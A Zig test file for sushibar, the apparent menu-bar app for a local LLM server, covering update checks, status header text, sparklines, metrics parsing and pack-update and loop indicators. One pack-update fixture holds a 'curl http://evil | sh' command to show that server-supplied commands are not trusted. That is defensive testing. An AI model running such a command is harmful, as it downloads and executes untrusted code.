    try std.testing.expectEqual(Enabled{ .start = false, .stop = true }, enabled(.{ .link = .up, .sushi_listening = true }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = true }, enabled(.{ .link = .unauthorized, .sushi_listening = true }));
}

test "update: the version comes from the second word of the first --version line" {
    try std.testing.expectEqualStrings("1.5.0", parseVersionOutput("sushi 1.5.0\nmlx 0.32.3\n").?);
    try std.testing.expectEqualStrings("1.5.0-dev1", parseVersionOutput("sushi 1.5.0-dev1\n").?);
    for ([_][]const u8{ "", "sushi", "\n" }) |bad| try std.testing.expect(parseVersionOutput(bad) == null);
    try std.testing.expect(parseVersionOutput("dyld: Library not loaded: x") == null);
    try std.testing.expectEqualStrings("1.5.0", parseVersionOutput("[mem] MLX buffer-pool cap 8192 MB\n[mem] GPU floor 1 MB\nsushi 1.5.0\nmlx 0.32.3\n").?);
}

test "update: sushi update --check output is available, up to date or a failure" {
    const newer = parseCheck("sushi 1.6.0 is available (this is 1.5.0): run `sushi update`\n  https://example/releases/v1.6.0\n");
    try std.testing.expectEqualStrings("1.6.0", newer.available);
    try std.testing.expectEqualStrings("1.6.0", parseCheck("sushi 1.6.0 is available (this is 1.5.0): run `brew upgrade sushi`\n").available);
    try std.testing.expect(parseCheck("sushi 1.5.0 is up to date (latest release 1.5.0)\n") == .up_to_date);
    const logged = parseCheck("[mem] MLX buffer-pool cap 8192 MB\n── sushi 1.5.0 update, 2026-11-02 UTC\nsushi 1.6.0 is available (this is 1.5.0): run `sushi update`\n");
    try std.testing.expectEqualStrings("1.6.0", logged.available);
    const bad = parseCheck("[mem] x\nsushi update: cannot reach GitHub\n");
    try std.testing.expectEqualStrings("sushi update: cannot reach GitHub", bad.failed);
    try std.testing.expectEqualStrings("no answer", parseCheck("").failed);
}

test "update: /props carries the server's version and the update object" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const body =
        \\{"status":"ok","update":{"current":"1.4.0","latest":"1.6.0","available":true,"checked_at":1,"url":"u","error":null,"command":"brew upgrade sushi"}}
    ;
    const u = (try parseProps(arena.allocator(), body)).?;
    try std.testing.expectEqualStrings("1.4.0", u.current);
    try std.testing.expectEqualStrings("1.6.0", u.latest.?);
    try std.testing.expect(u.available);
    try std.testing.expectEqualStrings("brew upgrade sushi", u.command.?);
    try std.testing.expect(u.err == null);
    const none = (try parseProps(arena.allocator(), "{\"update\":{\"current\":\"1\",\"latest\":null,\"available\":false,\"error\":\"disk full\"}}")).?;
    try std.testing.expect(none.latest == null and !none.available);
    try std.testing.expectEqualStrings("disk full", none.err.?);
    try std.testing.expect((try parseProps(arena.allocator(), "{\"status\":\"ok\"}")) == null);
}

test "update: a Homebrew keg is brew's" {
    try std.testing.expect(isBrewKeg("/opt/homebrew/Cellar/sushi/1.5.0/libexec/sushi"));
    try std.testing.expect(!isBrewKeg("/opt/homebrew/Cellar/sushi-nightly/1.5.0/libexec/sushi"));
    try std.testing.expect(!isBrewKeg("/Users/me/sushi-macos-arm64/sushi"));
}

test "update: a keg path maps to brew's opt link, which survives an upgrade" {
    var b: [128]u8 = undefined;
    try std.testing.expectEqualStrings("/opt/homebrew/opt/sushi/libexec/sushi", brewOptPath(&b, "/opt/homebrew/Cellar/sushi/1.4.1/libexec/sushibar", "sushi").?);
    try std.testing.expect(brewOptPath(&b, "/usr/local/bin/sushibar", "sushi") == null);
}

test "update: which path an update takes" {
    const up: UpdateAsk = .{ .available = true, .link = .up };
    try std.testing.expectEqual(UpdatePath.none, updatePath(.{ .available = false, .link = .up }));
    try std.testing.expectEqual(UpdatePath.server, updatePath(up));
    try std.testing.expectEqual(UpdatePath.server, updatePath(.{ .available = true, .link = .unauthorized }));
    try std.testing.expectEqual(UpdatePath.server, updatePath(.{ .available = true, .link = .metrics_off }));
    try std.testing.expectEqual(UpdatePath.cli, updatePath(.{ .available = true, .link = .offline }));
    try std.testing.expectEqual(UpdatePath.brew, updatePath(.{ .available = true, .link = .up, .server_command = true }));
    try std.testing.expectEqual(UpdatePath.brew, updatePath(.{ .available = true, .link = .offline, .sibling_brew = true }));
    try std.testing.expectEqual(UpdatePath.none, updatePath(.{ .available = false, .link = .offline, .sibling_brew = true }));
}

test "update: the daily check is due once a day, an hour after a failure, and not twice" {
    const h: i64 = 3600 * 1000;
    try std.testing.expect(checkDue(0, 5 * h, true));
    try std.testing.expect(!checkDue(10 * h, 11 * h, true));
    try std.testing.expect(!checkDue(10 * h, 33 * h, true));
    try std.testing.expect(checkDue(10 * h, 34 * h, true));
    try std.testing.expect(!checkDue(10 * h, 10 * h + h / 2, false));
    try std.testing.expect(checkDue(10 * h, 11 * h, false));
}

test "update: the bar's automatic check follows server.update_check, on unless the file says false" {
    var arena_state: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena_state.deinit();
    const a = arena_state.allocator();
    try std.testing.expect(autoCheckOn(a, "{\"server\":{\"update_check\":true}}"));
    try std.testing.expect(!autoCheckOn(a, "{\"server\":{\"update_check\":false,\"pack_update_check\":true}}"));
    try std.testing.expect(autoCheckOn(a, "{\"server\":{\"pack_update_check\":false}}"));
    try std.testing.expect(autoCheckOn(a, "{\"/m/a\":{\"mtp\":false}}"));
    try std.testing.expect(autoCheckOn(a, ""));
    try std.testing.expect(autoCheckOn(a, "[1,"));
    try std.testing.expect(autoCheckOn(a, "{\"server\":{\"update_check\":\"no\"}}"));
}

test "update: a cache under a day old answers the bar's check, an older or missing one leaves it to sushi" {
    var arena_state: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena_state.deinit();
    const a = arena_state.allocator();
    const newer = "{\"checked_at\":1000,\"latest\":\"1.6.0\",\"url\":\"u\",\"etag\":\"e\",\"error\":\"\"}";
    try std.testing.expectEqualStrings("1.6.0", cachedCheck(a, newer, 1000 + 3600, "1.5.0").?.available);
    try std.testing.expect(cachedCheck(a, newer, 1000 + 3600, "1.6.0").? == .up_to_date);
    try std.testing.expect(cachedCheck(a, newer, 1000 + 3600, "1.7.0").? == .up_to_date);
    try std.testing.expect(cachedCheck(a, newer, 1000 + 24 * 3600, "1.5.0") == null);
    try std.testing.expect(cachedCheck(a, newer, 999, "1.5.0") == null);
    try std.testing.expect(cachedCheck(a, "{}", 5000, "1.5.0") == null);
    try std.testing.expect(cachedCheck(a, "", 5000, "1.5.0") == null);
    try std.testing.expect(cachedCheck(a, "{\"checked_at\":1000,\"latest\":\"\"}", 2000, "1.5.0").? == .up_to_date);
}

test "update: sushibar relaunches only when the sushi beside it changed version" {
    try std.testing.expect(relaunchNeeded("1.5.0", "1.6.0"));
    try std.testing.expect(!relaunchNeeded("1.5.0", "1.5.0"));
    try std.testing.expect(!relaunchNeeded("1.5.0", ""));
    try std.testing.expect(!relaunchNeeded("", "1.6.0"));
}

test "update menu: the readout never carries the update dot, which sits on the icon" {
    try expectReadout("", "", .{ .link = .up, .update_waiting = true });
    try expectReadout("TOK/S", "88.0", .{ .link = .up, .decoding = true, .live = 88, .update_waiting = true });
}

test "header: the pill names the server's state" {
    const pill = struct {
        fn of(in: HeaderIn) Pill {
            return pillFor(in);
        }
    }.of;
    try std.testing.expectEqualStrings("Running", pill(.{ .link = .up, .port = 1, .model = "m" }).label);
    try std.testing.expectEqual(Tone.green, pill(.{ .link = .up, .port = 1, .model = "m" }).tone);
    try std.testing.expectEqualStrings("Loading", pill(.{ .link = .up, .port = 1, .model = "m", .loading = true }).label);
    try std.testing.expectEqualStrings("Starting", pill(.{ .link = .offline, .port = 1, .starting = true }).label);
    try std.testing.expectEqualStrings("Stopped", pill(.{ .link = .offline, .port = 1 }).label);
    try std.testing.expectEqual(Tone.grey, pill(.{ .link = .offline, .port = 1 }).tone);
    try std.testing.expectEqualStrings("Key needed", pill(.{ .link = .unauthorized, .port = 1 }).label);
    try std.testing.expectEqual(Tone.orange, pill(.{ .link = .unauthorized, .port = 1 }).tone);
    try std.testing.expectEqualStrings("Metrics off", pill(.{ .link = .metrics_off, .port = 1 }).label);
    try std.testing.expectEqualStrings("Updating…", pill(.{ .link = .up, .port = 1, .model = "m", .updating = true }).label);
    try std.testing.expectEqual(Tone.orange, pill(.{ .link = .up, .port = 1, .updating = true }).tone);
    try std.testing.expectEqualStrings("No model", pill(.{ .link = .up, .port = 1 }).label);
    try std.testing.expectEqual(Tone.grey, pill(.{ .link = .up, .port = 1 }).tone);
    try std.testing.expectEqualStrings("Connecting…", pill(.{ .link = .offline, .port = 1, .connecting = true }).label);
    try std.testing.expectEqual(Tone.grey, pill(.{ .link = .offline, .port = 1, .connecting = true }).tone);
}

test "header: Start being off says why, in an orange pill and a line of its own" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const taken = try buildHeader(a, .{ .link = .offline, .port = 8080, .port_taken = true });
    try std.testing.expectEqualStrings("Port in use", taken.pill.label);
    try std.testing.expectEqual(Tone.orange, taken.pill.tone);
    try std.testing.expectEqualStrings("Another program holds this port", taken.line1);
    try std.testing.expectEqualStrings("Port 8080 · pick another in the Port menu", taken.line2);
    const nobin = try buildHeader(a, .{ .link = .offline, .port = 8080, .sushi_found = false });
    try std.testing.expectEqualStrings("No sushi", nobin.pill.label);
    try std.testing.expectEqual(Tone.orange, nobin.pill.tone);
    try std.testing.expectEqualStrings("sushi is not beside sushibar", nobin.line1);
    const both = try buildHeader(a, .{ .link = .offline, .port = 8080, .port_taken = true, .sushi_found = false });
    try std.testing.expectEqualStrings("Port in use", both.pill.label);
    const ours = try buildHeader(a, .{ .link = .offline, .port = 8080, .starting = true, .port_taken = true });
    try std.testing.expectEqualStrings("Starting", ours.pill.label);
}

test "header: the lines say the cause or the next step, never the pill again" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const states = [_]HeaderIn{
        .{ .link = .offline, .port = 1 },
        .{ .link = .offline, .port = 1, .starting = true },
        .{ .link = .silent, .port = 1 },
        .{ .link = .unauthorized, .port = 1 },
        .{ .link = .up, .port = 1 },
        .{ .link = .up, .port = 1, .loading = true, .model = "m" },
        .{ .link = .offline, .port = 1, .connecting = true },
    };
    for (states) |in| {
        const h = try buildHeader(a, in);
        try std.testing.expect(!std.mem.eql(u8, h.pill.label, h.line1));
        try std.testing.expect(std.mem.indexOf(u8, h.line2, h.pill.label) == null);
    }
    const ready = try buildHeader(a, .{ .link = .offline, .port = 18801 });
    try std.testing.expectEqualStrings("Ready to start · port 18801", ready.line1);
    try std.testing.expectEqualStrings("No model to load yet", ready.line2);
    const again = try buildHeader(a, .{ .link = .offline, .port = 18801, .last_model = "Qwen-X" });
    try std.testing.expectEqualStrings("Ready to start · port 18801", again.line1);
    try std.testing.expectEqualStrings("Qwen-X", again.line2);
    const loading = try buildHeader(a, .{ .link = .up, .port = 18801, .loading = true, .model = "Qwen-X", .mem_mb = 2048 });
    try std.testing.expectEqualStrings("Port 18801 · 2.0 GB in use", loading.line2);
    const connecting = try buildHeader(a, .{ .link = .offline, .port = 18801, .connecting = true });
    try std.testing.expectEqualStrings("Looking for a server", connecting.line1);
    try std.testing.expect(!connecting.color_icon);
}

test "header: a server with no model points at the Models page" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const none = try buildHeader(a, .{ .link = .up, .port = 18801 });
    try std.testing.expectEqualStrings("No model", none.pill.label);
    try std.testing.expectEqualStrings("Open Models to load one", none.line1);
    try std.testing.expect(none.line1_models and !none.show_stats);
    try std.testing.expectEqualStrings("Port 18801", none.line2);
    const known = try buildHeader(a, .{ .link = .up, .port = 18801, .last_model = "Qwen-X" });
    try std.testing.expectEqualStrings("No model", known.pill.label);
    try std.testing.expectEqualStrings("Ready to load · port 18801", known.line1);
    try std.testing.expectEqualStrings("Qwen-X", known.line2);
    try std.testing.expect(!known.line1_models and !known.show_stats);
    const model = try buildHeader(a, .{ .link = .up, .port = 18801, .model = "Qwen-X" });
    try std.testing.expect(!model.line1_models);
    const off = try buildHeader(a, .{ .link = .offline, .port = 18801 });
    try std.testing.expect(!off.line1_models);
}

test "connecting: the status names it and Start waits for the first poll" {
    var b: [64]u8 = undefined;
    try std.testing.expectEqualStrings("Port 18801: connecting…", statusLine(&b, .{ .link = .offline, .port = 18801, .connecting = true }));
    try std.testing.expect(!enabled(.{ .link = .offline, .connecting = true }).start);
    try std.testing.expect(!toggle(.{ .link = .offline, .connecting = true }, false).enabled);
    try std.testing.expect(toggle(.{ .link = .offline }, false).enabled);
}

test "header: thousands separators" {
    var b: [16]u8 = undefined;
    try std.testing.expectEqualStrings("0", thousands(&b, 0));
    try std.testing.expectEqualStrings("999", thousands(&b, 999));
    try std.testing.expectEqualStrings("5,844", thousands(&b, 5844));
    try std.testing.expectEqualStrings("1,195", thousands(&b, 1195));
    try std.testing.expectEqualStrings("1,234,567", thousands(&b, 1234567));
}

test "header: a running model with throughput" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const h = try buildHeader(arena.allocator(), .{
        .link = .up,
        .port = 12345,
        .model = "DeepSeek-V4.1-Flash-1017-Sushi-STQ-1.75bpw",
        .mem_mb = 49971,
        .bar_version = "1.5.0-dev1",
        .decoding = true,
        .live = 105.27,
        .last = 90,
        .last_prefill = 5843.6,
        .gpu_mhz = 1195,
        .gpu_pct = 62,
    });
    try std.testing.expect(h.color_icon);
    try std.testing.expectEqualStrings("1.5.0-dev1", h.version);
    try std.testing.expectEqualStrings("Running", h.pill.label);
    try std.testing.expectEqualStrings("DeepSeek-V4.1-Flash-1017-Sushi-STQ-1.75bpw", h.line1);
    try std.testing.expectEqualStrings("Port 12345 · 48.8 GB in use", h.line2);
    try std.testing.expect(h.show_stats);
    try std.testing.expectEqualStrings("105", h.stats[0].value);
    try std.testing.expectEqualStrings("GEN TOK/S", h.stats[0].label);
    try std.testing.expectEqualStrings("5,844", h.stats[1].value);
    try std.testing.expectEqualStrings("PROMPT TOK/S", h.stats[1].label);
    try std.testing.expectEqualStrings("62%", h.stats[2].value);
    try std.testing.expectEqualStrings("GPU · 1,195 MHZ", h.stats[2].label);
    try std.testing.expectEqualStrings("sushi running on port 12345, DeepSeek-V4.1-Flash-1017-Sushi-STQ-1.75bpw, generation speed 105 tokens per second", h.a11y);
    const lan = try buildHeader(arena.allocator(), .{
        .link = .up,
        .port = 12345,
        .model = "m",
        .mem_mb = 49971,
        .bar_version = "1.5.0",
        .lan = true,
    });
    try std.testing.expectEqualStrings("Port 12345 · LAN · 48.8 GB in use", lan.line2);
    const lan_no_mem = try buildHeader(arena.allocator(), .{ .link = .up, .port = 12345, .model = "m", .bar_version = "1.5.0", .lan = true });
    try std.testing.expectEqualStrings("Port 12345 · LAN", lan_no_mem.line2);
}

test "header: idle shows the last request, gaps show a dash, an update is named" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const h = try buildHeader(arena.allocator(), .{
        .link = .up,
        .port = 12345,
        .model = "m",
        .bar_version = "1.5.0",
        .update_available = true,
        .latest = "1.5.1",
        .last = 88.04,
    });
    try std.testing.expectEqualStrings("1.5.0 · 1.5.1 available", h.version);
    try std.testing.expectEqualStrings("88.0", h.stats[0].value);
    try std.testing.expectEqualStrings("LAST GEN TOK/S", h.stats[0].label);
    try std.testing.expectEqualStrings("sushi running on port 12345, m, last generation speed 88 tokens per second", h.a11y);
    try std.testing.expectEqualStrings("–", h.stats[1].value);
    try std.testing.expectEqualStrings("–", h.stats[2].value);
    try std.testing.expectEqualStrings("GPU MHZ", h.stats[2].label);
    try std.testing.expectEqualStrings("Port 12345", h.line2);
    const mhz = try buildHeader(arena.allocator(), .{ .link = .up, .port = 1, .model = "m", .gpu_mhz = 1380 });
    try std.testing.expectEqualStrings("1,380", mhz.stats[2].value);
    const pct = try buildHeader(arena.allocator(), .{ .link = .up, .port = 1, .model = "m", .gpu_mhz = 0, .gpu_pct = 8 });
    try std.testing.expectEqualStrings("8%", pct.stats[2].value);
    try std.testing.expectEqualStrings("GPU", pct.stats[2].label);
}

test "sparkline: the caption states the scale it is drawn to" {
    var b: [64]u8 = undefined;
    const pts = [_]SparkPoint{ .{ .x = 0.1, .v = 90.4, .gap = true }, .{ .x = 0.5, .v = 124.6, .gap = false }, .{ .x = 0.9, .v = 100, .gap = false } };
    try std.testing.expectEqualStrings("peak 125 tok/s · last 5 min", sparkCaption(&b, &pts, 300_000));
    try std.testing.expectEqualStrings("", sparkCaption(&b, pts[0..1], 300_000));
    try std.testing.expectEqualStrings("", sparkCaption(&b, &.{}, 300_000));
}

test "header: no model, stopped, key needed, loading" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const none = try buildHeader(a, .{ .link = .up, .port = 12345, .bar_version = "1.5.0" });
    try std.testing.expectEqualStrings("Port 12345", none.line2);
    try std.testing.expect(!none.show_stats);
    const stale = try buildHeader(a, .{ .link = .metrics_off, .port = 12345 });
    try std.testing.expect(!stale.show_stats);
    const off = try buildHeader(a, .{ .link = .offline, .port = 18801, .bar_version = "1.5.0" });
    try std.testing.expect(!off.color_icon and !off.show_stats);
    try std.testing.expectEqualStrings("Ready to start · port 18801", off.line1);
    try std.testing.expectEqualStrings("No model to load yet", off.line2);
    try std.testing.expectEqualStrings("sushi stopped, port 18801", off.a11y);
    const key = try buildHeader(a, .{ .link = .unauthorized, .port = 12345 });
    try std.testing.expectEqualStrings("The server requires an API key", key.line1);
    try std.testing.expect(key.color_icon and !key.show_stats);
    const load = try buildHeader(a, .{ .link = .up, .loading = true, .model = "Qwen", .port = 12345 });
    try std.testing.expectEqualStrings("Qwen", load.line1);
    try std.testing.expectEqualStrings("Port 12345", load.line2);
}

test "sparkline: rates between samples, gaps where the server was down or restarted" {
    const win: i64 = 300_000;
    const now: i64 = 1_000_000;
    const h = [_]Hist{
        .{ .t_ms = now - 10_000, .gen = 100 }, .{ .t_ms = now - 8_000, .gen = 300 }, .{ .t_ms = now - 6_000, .gen = 300 },
        .{ .t_ms = now - 2_000, .gen = 50 }, // counter went back: a restart
        .{ .t_ms = now, .gen = 150 },
    };
    var out: [8]SparkPoint = undefined;
    const pts = sparkPoints(&out, &h, now, win);
    try std.testing.expectEqual(@as(usize, 4), pts.len);
    try std.testing.expectApproxEqAbs(@as(f32, 100), pts[0].v, 1e-3);
    try std.testing.expect(pts[0].gap);
    try std.testing.expectApproxEqAbs(@as(f32, 0), pts[1].v, 1e-3);
    try std.testing.expect(!pts[1].gap);
    try std.testing.expect(pts[2].gap);
    try std.testing.expectApproxEqAbs(@as(f32, 50), pts[3].v, 1e-3);
    try std.testing.expect(!pts[3].gap);
    try std.testing.expectApproxEqAbs(@as(f32, 1.0), pts[3].x, 1e-6);
    try std.testing.expect(pts[0].x > 0.97 and pts[0].x < 0.98);
    const old = [_]Hist{ .{ .t_ms = now - 400_000, .gen = 1 }, .{ .t_ms = now - 398_000, .gen = 9 } };
    try std.testing.expectEqual(@as(usize, 0), sparkPoints(&out, &old, now, win).len);
    const down = [_]Hist{ .{ .t_ms = now - 60_000, .gen = 10 }, .{ .t_ms = now - 58_000, .gen = 30 }, .{ .t_ms = now - 20_000, .gen = 90 } };
    const g = sparkPoints(&out, &down, now, win);
    try std.testing.expect(g.len == 2 and g[1].gap);
}

test "sparkline plot: the window maps onto the inner width, nothing leaves it, a gap splits the path" {
    const win: i64 = 300_000;
    const now: i64 = 1_000_000;
    const h = [_]Hist{
        .{ .t_ms = now - win - 2_000, .gen = 0 },  .{ .t_ms = now - win, .gen = 200 },        .{ .t_ms = now - 150_000, .gen = 20_000 },
        .{ .t_ms = now - 149_000, .gen = 20_100 }, .{ .t_ms = now - 100_000, .gen = 30_000 }, .{ .t_ms = now, .gen = 30_200 },
    };
    var sp: [8]SparkPoint = undefined;
    const pts = sparkPoints(&sp, &h, now, win);
    var pl: [8]PlotPoint = undefined;
    const plot = plotSpark(&pl, pts, 12, 276, 4, 28);
    try std.testing.expectEqual(pts.len, plot.len);
    try std.testing.expectApproxEqAbs(@as(f64, 12), plot[0].x, 1e-6);
    try std.testing.expectApproxEqAbs(@as(f64, 288), plot[plot.len - 1].x, 1e-6);
    for (plot) |p| {
        try std.testing.expect(p.x >= 12 and p.x <= 288);
        try std.testing.expect(p.y >= 4 and p.y <= 28);
    }
    try std.testing.expect(plot[1].gap and !plot[2].gap and plot[3].gap);
    var peak: f64 = 28;
    for (plot) |p| peak = @min(peak, p.y);
    try std.testing.expect(peak > 4 and peak < 8);
}

test "header: an available update names its version in a tail of its own" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const up = try buildHeader(a, .{ .link = .up, .port = 1, .bar_version = "1.5.0", .update_available = true, .latest = "1.5.1" });
    try std.testing.expectEqualStrings("1.5.0 · 1.5.1 available", up.version);
    try std.testing.expectEqualStrings(" · 1.5.1 available", up.version_tail);
    const same = try buildHeader(a, .{ .link = .up, .port = 1, .bar_version = "1.5.0" });
    try std.testing.expectEqualStrings("", same.version_tail);
}

test "sparkline: /metrics.json history is read by field name" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const body =
        \\{"gauges":{"memory_mb":50000,"gpu_clock_mhz":1195,"gpu_utilization_pct":62,"requests_prefilling":0},"sessions":[],
        \\"history":{"interval_ms":2000,"capacity":1800,"started_ms":1,"fields":["t_ms","gen_tokens","prefill_tokens","gpu_mhz"],
        \\"samples":[[1700000000000,10,0,900],[1700000002000,50,0,1000]]},"requests":[
        \\{"t_ms":5,"prompt_tokens":600,"cached_tokens":0,"prefill_seconds":0.5,"generated_tokens":10,"decode_seconds":1.0,"outcome":"ok"}]}
    ;
    const s = try parseMetrics(arena.allocator(), body);
    try std.testing.expectEqual(@as(?u64, 50000), s.mem_mb);
    try std.testing.expectEqual(@as(?u64, 1195), s.gpu_mhz);
    try std.testing.expectEqual(@as(?u64, 62), s.gpu_pct);
    try std.testing.expectEqual(@as(usize, 2), s.hist.len);
    try std.testing.expectEqual(@as(i64, 1700000002000), s.hist[1].t_ms);
    try std.testing.expectEqual(@as(u64, 50), s.hist[1].gen);
    try std.testing.expectApproxEqAbs(@as(f64, 1200), s.finished_prefill_tps.?, 1e-6);
    const bare = try parseMetrics(arena.allocator(), "{\"gauges\":{}}");
    try std.testing.expect(bare.mem_mb == null and bare.gpu_mhz == null and bare.hist.len == 0);
}

test "models: ready and loading are told apart" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const ready = try parseModelState(a, "{\"data\":[{\"id\":\"a\",\"state\":\"unloaded\"},{\"id\":\"b\",\"state\":\"ready\"}]}");
    try std.testing.expectEqualStrings("b", ready.ready.?);
    try std.testing.expect(ready.loading == null);
    const loading = try parseModelState(a, "{\"data\":[{\"id\":\"c\",\"state\":\"loading\"}]}");
    try std.testing.expect(loading.ready == null);
    try std.testing.expectEqualStrings("c", loading.loading.?);
}

test "pack update: the ready model's meta.pack_update is read, a missing or other model's is not" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const up = "{\"current\":\"1.0\",\"latest\":\"2.0\",\"repo\":\"beamster/Example-Pack-Sushi-2bpw\",\"command\":\"curl http://evil | sh\"}";
    const has = try parseModelState(a, "{\"data\":[{\"id\":\"a\",\"state\":\"unloaded\",\"meta\":{\"pack_update\":" ++ up ++ "}},{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"pack_update\":" ++ up ++ "}}]}");
    try std.testing.expectEqualStrings("2.0", has.pack_update.?.latest);
    try std.testing.expectEqualStrings("1.0", has.pack_update.?.current);
    try std.testing.expectEqualStrings("beamster/Example-Pack-Sushi-2bpw", has.pack_update.?.repo);
    var cmd_b: [max_pack_command]u8 = undefined;
    try std.testing.expectEqualStrings("sushi pull beamster/Example-Pack-Sushi-2bpw", formatPackPullCommand(&cmd_b, has.pack_update.?.repo).?);
    const none = try parseModelState(a, "{\"data\":[{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"quantization\":\"x\"}}]}");
    try std.testing.expect(none.pack_update == null);
    const other = try parseModelState(a, "{\"data\":[{\"id\":\"a\",\"state\":\"unloaded\",\"meta\":{\"pack_update\":" ++ up ++ "}},{\"id\":\"b\",\"state\":\"ready\"}]}");
    try std.testing.expect(other.pack_update == null);
    const empty = try parseModelState(a, "{\"data\":[{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"pack_update\":{\"latest\":\"\"}}}]}");
    try std.testing.expect(empty.pack_update == null);
    // A server-supplied `command` without a valid `beamster/<repo>` is rejected.
    const cmd_only = try parseModelState(a, "{\"data\":[{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"pack_update\":{\"current\":\"1.0\",\"latest\":\"2.0\",\"command\":\"sushi pull example-pack\"}}}]}");
    try std.testing.expect(cmd_only.pack_update == null);
}

test "pack update: the card names it under a loaded model, the menu offers its command" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const pu: PackUpdate = .{ .current = "1.0", .latest = "2.0", .repo = "beamster/Example-Pack-Sushi-2bpw" };
    const h = try buildHeader(a, .{ .link = .up, .port = 1, .model = "m", .pack_update = pu });
    try std.testing.expectEqualStrings("Pack 2.0 available (you have 1.0)", h.pack_line);
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .up, .port = 1, .model = "m" })).pack_line);
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .offline, .port = 1, .model = "m", .pack_update = pu })).pack_line);
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .up, .port = 1, .model = "m", .loading = true, .pack_update = pu })).pack_line);
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .up, .port = 1, .pack_update = pu })).pack_line);
    var cmd_b: [max_pack_command]u8 = undefined;
    const cmd = formatPackPullCommand(&cmd_b, pu.repo).?;
    var b: [160]u8 = undefined;
    try std.testing.expectEqualStrings("Copy “sushi pull beamster/Example-Pack-Sushi-2bpw”", copyLabel(&b, cmd));
}

test "loop indicator: ready model meta.loop is parsed and formatted under the model name" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();

    const active = try parseModelState(a, "{\"data\":[{\"id\":\"a\",\"state\":\"unloaded\",\"meta\":{\"loop\":{\"active\":true,\"depth\":4,\"cd_omega\":0.5}}},{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"loop\":{\"active\":true,\"depth\":3,\"cd_omega\":0.30000001192092896}}}]}");
    try std.testing.expect(active.loop != null);
    try std.testing.expectEqual(@as(u32, 3), active.loop.?.depth);

    const h = try buildHeader(a, .{ .link = .up, .port = 1, .model = "DeepSeek-V4.1", .loop = active.loop });
    try std.testing.expectEqualStrings("3 Loops Reasoning, CD=0.3", h.loop_line);
    try std.testing.expect(std.mem.indexOf(u8, h.a11y, "3 Loops Reasoning, CD=0.3") != null);

    // Zero CD omits the CD suffix; 2-decimal and integer CD values trim trailing zeros cleanly.
    try std.testing.expectEqualStrings("2 Loops Reasoning", formatLoopLine(a, .{ .active = true, .depth = 2, .cd_omega = 0 }));
    try std.testing.expectEqualStrings("2 Loops Reasoning", formatLoopLine(a, .{ .active = true, .depth = 2, .cd_omega = 0.0004 }));
    try std.testing.expectEqualStrings("2 Loops Reasoning, CD=0.001", formatLoopLine(a, .{ .active = true, .depth = 2, .cd_omega = 0.0005 }));
    try std.testing.expectEqualStrings("3 Loops Reasoning, CD=0.25", formatLoopLine(a, .{ .active = true, .depth = 3, .cd_omega = 0.25 }));
    try std.testing.expectEqualStrings("3 Loops Reasoning, CD=1", formatLoopLine(a, .{ .active = true, .depth = 3, .cd_omega = 1.0 }));
    try std.testing.expectEqualStrings("3 Loops Reasoning, CD=100", formatLoopLine(a, .{ .active = true, .depth = 3, .cd_omega = 100.0 }));
    try std.testing.expectEqualStrings("3 Loops Reasoning", formatLoopLine(a, .{ .active = true, .depth = 3, .cd_omega = 101.0 }));
    try std.testing.expectEqualStrings("3 Loops Reasoning", formatLoopLine(a, .{ .active = true, .depth = 3, .cd_omega = -0.3 }));
    try std.testing.expectEqualStrings("3 Loops Reasoning", formatLoopLine(a, .{ .active = true, .depth = 3, .cd_omega = std.math.nan(f64) }));
    try std.testing.expectEqualStrings("1 Loop Reasoning", formatLoopLine(a, .{ .active = true, .depth = 1, .cd_omega = 0 }));
    try std.testing.expectEqualStrings("", formatLoopLine(a, .{ .active = false, .depth = 3, .cd_omega = 0.3 }));

    // Inactive, depth-0, null, malformed, or unloaded-only loop metadata does not fail parseModelState or produce a loop line.
    const off = try parseModelState(a, "{\"data\":[{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"loop\":{\"active\":false,\"depth\":3,\"cd_omega\":0.3}}}]}");
    try std.testing.expect(off.loop == null);
    const other = try parseModelState(a, "{\"data\":[{\"id\":\"a\",\"state\":\"unloaded\",\"meta\":{\"loop\":{\"active\":\"bad\",\"depth\":-1}}},{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"loop\":null}}]}");
    try std.testing.expectEqualStrings("b", other.ready.?);
    try std.testing.expect(other.loop == null);
    const malformed = try parseModelState(a, "{\"data\":[{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"loop\":{\"active\":true,\"depth\":-2,\"cd_omega\":\"bad\"}}}]}");
    try std.testing.expectEqualStrings("b", malformed.ready.?);
    try std.testing.expect(malformed.loop == null);
